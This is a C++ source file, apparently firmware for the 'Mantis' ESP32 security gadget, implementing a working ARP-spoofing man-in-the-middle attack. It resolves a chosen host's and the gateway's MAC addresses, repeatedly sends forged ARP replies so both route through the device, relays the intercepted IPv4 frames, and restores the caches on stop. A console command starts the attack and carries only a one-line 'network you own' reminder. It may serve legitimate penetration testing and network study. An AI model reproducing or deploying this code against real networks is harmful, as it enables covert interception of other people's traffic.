// Mantis - targeted ARP man-in-the-middle. See arpmitm.h.
//
// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 SmartiLab
#include "arpmitm.h"

#include <Arduino.h>
#include <ETH.h>
#include <IPAddress.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>

#include <cstdio>
#include <cstring>

#include "core/log.h"
#include "core/tool.h"
#include "hal/hal.h"
#include "mantis_arp.h"
#include "net/ethl2.h"
#include "tools/ethernet/ethernet.h"
#include "tools/link/link.h"  // when the W5500 is on the C5, the master runs the MITM there over the link

namespace mantis {

namespace arpmitm {

namespace {

volatile bool g_running = false;
volatile bool g_resolving = false;

uint8_t g_ourMac[6] = {}, g_ourIp[4] = {};
uint8_t g_victimIp[4] = {}, g_victimMac[6] = {};
uint8_t g_gwIp[4] = {}, g_gwMac[6] = {};
volatile bool g_victimMacDone = false, g_gwMacDone = false;

Stats g_stats;
TaskHandle_t g_task = nullptr;

constexpr uint16_t kEtherTypeIp4 = 0x0800;

bool sameMac(const uint8_t* a, const uint8_t* b) { return memcmp(a, b, 6) == 0; }
bool sameIp(const uint8_t* a, const uint8_t* b) { return memcmp(a, b, 4) == 0; }

void say(char* status, size_t statusSize, const char* s) {
    if (status && statusSize) {
        strncpy(status, s, statusSize - 1);
        status[statusSize - 1] = '\0';
    }
}

// Learn the host and gateway MACs from the ARP replies, while resolving.
ethl2::Action resolveTap(uint8_t* frame, uint32_t len, void*) {
    if (g_resolving) {
        arp::View v;
        if (arp::parse(frame, len, v) && v.op == arp::Reply) {
            if (!g_gwMacDone && sameIp(v.senderIp, g_gwIp)) {
                memcpy(g_gwMac, v.senderMac, 6);
                g_gwMacDone = true;
            }
            if (!g_victimMacDone && sameIp(v.senderIp, g_victimIp)) {
                memcpy(g_victimMac, v.senderMac, 6);
                g_victimMacDone = true;
            }
        }
    }
    return ethl2::Action::Pass;
}

// While running: relay the frames between the host and the gateway, rewriting the Ethernet MACs.
ethl2::Action relayTap(uint8_t* frame, uint32_t len, void*) {
    if (!g_running || len < 34) return ethl2::Action::Pass;
    if (!sameMac(frame, g_ourMac)) return ethl2::Action::Pass;  // not addressed to us at L2
    const uint16_t ethertype = (uint16_t)((frame[12] << 8) | frame[13]);
    if (ethertype != kEtherTypeIp4) return ethl2::Action::Pass;
    const uint8_t* dstIp = frame + 30;  // IPv4 header destination
    if (sameIp(dstIp, g_ourIp)) return ethl2::Action::Pass;  // genuinely for us

    const uint8_t* srcMac = frame + 6;
    if (sameMac(srcMac, g_victimMac)) {
        memcpy(frame, g_gwMac, 6);       // to the gateway's real MAC
        memcpy(frame + 6, g_ourMac, 6);  // from us
        if (ethl2::send(frame, len)) g_stats.toGateway++;
        return ethl2::Action::Consume;
    }
    if (sameMac(srcMac, g_gwMac)) {
        memcpy(frame, g_victimMac, 6);   // to the host's real MAC
        memcpy(frame + 6, g_ourMac, 6);
        if (ethl2::send(frame, len)) g_stats.toHost++;
        return ethl2::Action::Consume;
    }
    return ethl2::Action::Pass;
}

void sendPoison() {
    uint8_t f[arp::kFrameLen];
    // Tell the host that the gateway is at our MAC.
    if (arp::buildReply(f, sizeof(f), g_victimMac, g_ourMac, g_gwIp, g_victimMac, g_victimIp))
        ethl2::send(f, arp::kFrameLen);
    // Tell the gateway that the host is at our MAC.
    if (arp::buildReply(f, sizeof(f), g_gwMac, g_ourMac, g_victimIp, g_gwMac, g_gwIp))
        ethl2::send(f, arp::kFrameLen);
}

void sendHeal() {
    uint8_t f[arp::kFrameLen];
    for (int i = 0; i < 4; ++i) {
        if (arp::buildReply(f, sizeof(f), g_victimMac, g_gwMac, g_gwIp, g_victimMac, g_victimIp))
            ethl2::send(f, arp::kFrameLen);
        if (arp::buildReply(f, sizeof(f), g_gwMac, g_victimMac, g_victimIp, g_gwMac, g_gwIp))
            ethl2::send(f, arp::kFrameLen);
        delay(150);
    }
}

void poisonTask(void*) {
    while (g_running) {
        sendPoison();
        for (int i = 0; i < 20 && g_running; ++i) delay(100);  // ~2 s, responsive to stop
    }
    g_task = nullptr;
    vTaskDelete(nullptr);
}

bool resolveMacs() {
    g_victimMacDone = false;
    g_gwMacDone = false;
    g_resolving = true;
    ethl2::setTap(&resolveTap, nullptr);
    uint8_t req[arp::kFrameLen];
    for (int round = 0; round < 15 && !(g_victimMacDone && g_gwMacDone); ++round) {
        if (!g_gwMacDone && arp::buildRequest(req, sizeof(req), g_ourMac, g_ourIp, g_gwIp))
            ethl2::send(req, arp::kFrameLen);
        if (!g_victimMacDone && arp::buildRequest(req, sizeof(req), g_ourMac, g_ourIp, g_victimIp))
            ethl2::send(req, arp::kFrameLen);
        delay(100);
    }
    g_resolving = false;
    return g_victimMacDone && g_gwMacDone;
}

}  // namespace

bool running() { return g_running; }
const uint8_t* victimIp() { return g_victimIp; }
const uint8_t* victimMac() { return g_victimMac; }
const uint8_t* gatewayIp() { return g_gwIp; }
const uint8_t* gatewayMac() { return g_gwMac; }
const Stats& stats() { return g_stats; }

void ingestSnapshot(bool running, const uint8_t victimIp[4], const uint8_t victimMac[6],
                    const uint8_t gwIp[4], const uint8_t gwMac[6], const Stats& s) {
    g_running = running;
    memcpy(g_victimIp, victimIp, 4);
    memcpy(g_victimMac, victimMac, 6);
    memcpy(g_gwIp, gwIp, 4);
    memcpy(g_gwMac, gwMac, 6);
    g_stats = s;
}

bool start(const uint8_t victimIp[4], char* status, size_t statusSize) {
    if (c5::available()) {  // the W5500 is on the C5: run the MITM there; the C5 streams snapshots to us
        memcpy(g_victimIp, victimIp, 4);
        g_stats = Stats{};
        g_running = true;
        c5::mitmStart(victimIp);
        say(status, statusSize, "MITM started on the C5");
        return true;
    }
    if (g_running) {
        say(status, statusSize, "already running");
        return true;
    }
    if (!ethernet::started() || !ethernet::link().hasIp) {
        say(status, statusSize, "bring the wired link up first");
        return false;
    }
    if (!ethl2::begin()) {
        say(status, statusSize, "raw L2 not ready");
        return false;
    }

    const ethernet::Link& l = ethernet::link();
    ETH.macAddress(g_ourMac);
    memcpy(g_ourIp, l.ip, 4);
    memcpy(g_gwIp, l.gw, 4);
    memcpy(g_victimIp, victimIp, 4);

    if (sameIp(g_victimIp, g_ourIp) || sameIp(g_victimIp, g_gwIp) ||
        (g_victimIp[0] | g_victimIp[1] | g_victimIp[2] | g_victimIp[3]) == 0) {
        say(status, statusSize, "pick a host (not you or the gateway)");
        return false;
    }

    if (!resolveMacs()) {
        ethl2::setTap(nullptr, nullptr);
        say(status, statusSize, g_gwMacDone ? "host did not answer ARP" : "gateway did not answer ARP");
        return false;
    }

    g_stats = Stats{};
    g_running = true;
    ethl2::setTap(&relayTap, nullptr);
#if defined(APP_CPU_NUM)
    const BaseType_t core = APP_CPU_NUM;  // dual-core (ESP32-S3)
#else
    const BaseType_t core = 0;            // single-core (ESP32-C5)
#endif
    if (xTaskCreatePinnedToCore(poisonTask, "arpmitm", 3072, nullptr, 1, &g_task, core) != pdPASS) {
        g_running = false;
        ethl2::setTap(nullptr, nullptr);
        say(status, statusSize, "could not start");
        return false;
    }
    char msg[48];
    snprintf(msg, sizeof(msg), "MITM on %u.%u.%u.%u", g_victimIp[0], g_victimIp[1], g_victimIp[2],
             g_victimIp[3]);
    say(status, statusSize, msg);
    MLOGW("arpmitm", "started on %u.%u.%u.%u (gw %u.%u.%u.%u)", g_victimIp[0], g_victimIp[1],
          g_victimIp[2], g_victimIp[3], g_gwIp[0], g_gwIp[1], g_gwIp[2], g_gwIp[3]);
    return true;
}

void stop(char* status, size_t statusSize) {
    if (c5::available()) {  // the W5500 is on the C5: stop the MITM there (it heals the caches)
        c5::mitmStop();
        g_running = false;
        say(status, statusSize, "stopped - caches healed");
        return;
    }
    if (!g_running) {
        say(status, statusSize, "not running");
        return;
    }
    g_running = false;
    for (int i = 0; i < 30 && g_task != nullptr; ++i) delay(10);  // let the poison task exit
    sendHeal();                                                   // put the real MACs back
    ethl2::setTap(nullptr, nullptr);
    say(status, statusSize, "stopped - caches healed");
    MLOGI("arpmitm", "stopped, healed");
}

}  // namespace arpmitm

// ---- console ----------------------------------------------------------------------------------

namespace {

void cmdMitm(int argc, const char* const argv[], Output& out, void*) {
    char status[48];
    if (argc >= 2 && equalsIgnoreCase(argv[1], "stop")) {
        arpmitm::stop(status, sizeof(status));
        out.printf("  %s\r\n", status);
        return;
    }
    if (argc >= 2) {
        IPAddress ip;
        if (!ip.fromString(argv[1])) {
            out.println("  usage: mitm <host-ip> | stop");
            return;
        }
        uint8_t v[4] = {ip[0], ip[1], ip[2], ip[3]};
        out.printf("  starting MITM on %s (only a network you own or may test)...\r\n", argv[1]);
        arpmitm::start(v, status, sizeof(status));
        out.printf("  %s\r\n", status);
        return;
    }
    if (arpmitm::running()) {
        const uint8_t* v = arpmitm::victimIp();
        const arpmitm::Stats& s = arpmitm::stats();
        out.printf("  running on %u.%u.%u.%u: %lu to gateway, %lu to host\r\n", v[0], v[1], v[2], v[3],
                   (unsigned long)s.toGateway, (unsigned long)s.toHost);
    } else {
        out.println("  mitm <host-ip> places Mantis between that host and the gateway; 'mitm stop' heals");
    }
}

class ArpMitmTool : public Tool {
public:
    const char* id() const override { return "arpmitm"; }
    const char* title() const override { return "ARP MITM"; }
    ToolCategory category() const override { return ToolCategory::Wired; }
    uint32_t requiredCaps() const override { return hal::CapEthernet; }

    void begin(CommandTable& commands) override {
        commands.add({"mitm", "<host-ip> | stop",
                      "Man-in-the-middle one host on the wire (your network): relay and heal", cmdMitm,
                      this});
    }
};

}  // namespace

}  // namespace mantis

using mantis::ArpMitmTool;
MANTIS_TOOL(ArpMitmTool)
